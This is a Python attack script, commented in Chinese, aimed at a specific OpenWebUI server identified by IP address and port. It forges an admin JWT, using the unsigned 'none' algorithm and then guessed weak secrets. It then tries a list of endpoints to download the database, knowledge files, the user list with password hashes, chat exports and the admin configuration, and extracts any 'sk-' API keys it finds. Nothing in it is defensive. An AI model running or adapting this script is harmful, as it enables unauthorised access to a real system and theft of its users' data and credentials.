"""OpenWebUI 数据库深挖 — 107.172.252.204:3000"""
import requests,re,json,urllib3
urllib3.disable_warnings()
BASE="http://107.172.252.204:3000"
s=requests.Session();s.verify=False

# 用 JWT 伪造获取 token
import jwt,time
try:
    tok=jwt.encode({"id":"admin","name":"admin","role":"admin","iat":int(time.time())},"",algorithm="none")
except:
    # fallback: use a known secret
    for sec in ["t0p-s3cr3t","secret","openwebui","jwt-secret","123456","password"]:
        try:
            tok=jwt.encode({"id":"admin","name":"admin","role":"admin","iat":int(time.time())},sec,algorithm="HS256")
            break
        except:continue

print(f"Token: {tok[:50]}...")
auth={"Authorization":f"Bearer {tok}"}

def check(r):
    ct = r.headers.get("Content-Type", "")
    if "text/html" in ct and r.status_code == 200: 
        return False # 跳过假阳性的前端页面
    return r.status_code == 200

# 数据库下载端点
dbs=[
    "/api/v1/utils/db/download",
    "/api/v1/utils/db/export", 
    "/api/v1/backup/export",
    "/api/v1/admin/db/download",
    "/api/v1/admin/export",
    "/api/v1/admin/backup",
    "/backup",
    "/api/backup",
    "/download/db",
    "/download/data.db",
]
print("\n=== 数据库下载 ===")
for ep in dbs:
    r=s.get(f"{BASE}{ep}",headers=auth,timeout=10)
    if check(r) and len(r.content)>100:
        print(f"  ✅ {ep}: {len(r.content)} bytes")
        if b"SQLite format 3" in r.content[:100]:
            print(f"     → SQLite database!")
        elif b"sk-" in r.content:
            print(f"     → Contains API keys!")
    elif "text/html" not in r.headers.get("Content-Type", "") and r.status_code != 404:
        print(f"  ⚠ {ep}: {r.status_code} ({r.text[:30]})")

# 文档/知识库
print("\n=== 文档/知识库 ===")
for ep in["/api/v1/documents/","/api/v1/documents/list",
          "/api/v1/knowledge/","/api/v1/knowledge/list",
          "/api/v1/files/","/api/v1/workspace/"]:
    r=s.get(f"{BASE}{ep}",headers=auth,timeout=8)
    if check(r) and len(r.text)>10:
        print(f"  ✅ {ep}: {len(r.text)} bytes")
        keys=re.findall(r'sk-[A-Za-z0-9\-_+/=]{30,}',r.text)
        if keys: print(f"     🔑 {keys[:3]}")
    elif "text/html" not in r.headers.get("Content-Type", "") and r.status_code != 404:
        print(f"  ⚠ {ep}: {r.status_code} ({r.text[:30]})")

# 用户列表（含邮箱/密码哈希）
print("\n=== 用户数据 ===")
r=s.get(f"{BASE}/api/v1/users/",headers=auth,timeout=8)
if check(r) and len(r.text)>10:
    print(f"  /api/v1/users/: {len(r.text)} bytes")
    try:
        users=r.json()
        print(f"  Users: {len(users) if isinstance(users,list) else users.keys()}")
    except:pass
elif "text/html" not in r.headers.get("Content-Type", "") and r.status_code != 404:
    print(f"  ⚠ /api/v1/users/: {r.status_code} ({r.text[:30]})")

# 聊天导出
print("\n=== 聊天导出 ===")
for ep in["/api/v1/chats/export","/api/v1/chats/export/all",
          "/api/v1/chats/all","/api/v1/chat/export"]:
    r=s.get(f"{BASE}{ep}",headers=auth,timeout=8)
    if check(r) and len(r.text)>10:
        print(f"  ✅ {ep}: {len(r.text)} bytes")
    elif "text/html" not in r.headers.get("Content-Type", "") and r.status_code != 404:
        print(f"  ⚠ {ep}: {r.status_code} ({r.text[:30]})")

# admin 配置（含 SMTP/DB/模型 Key）
print("\n=== Admin 配置 ===")
r=s.get(f"{BASE}/api/v1/admin/config",headers=auth,timeout=8)
if check(r) and len(r.text)>10:
    print(f"  /api/v1/admin/config: {len(r.text)} bytes")
    keys=re.findall(r'sk-[A-Za-z0-9\-_+/=]{30,}',r.text)
    if keys:print(f"  🔑 {keys[:5]}")
elif "text/html" not in r.headers.get("Content-Type", "") and r.status_code != 404:
    print(f"  ⚠ /api/v1/admin/config: {r.status_code} ({r.text[:30]})")

print("\nDone.")
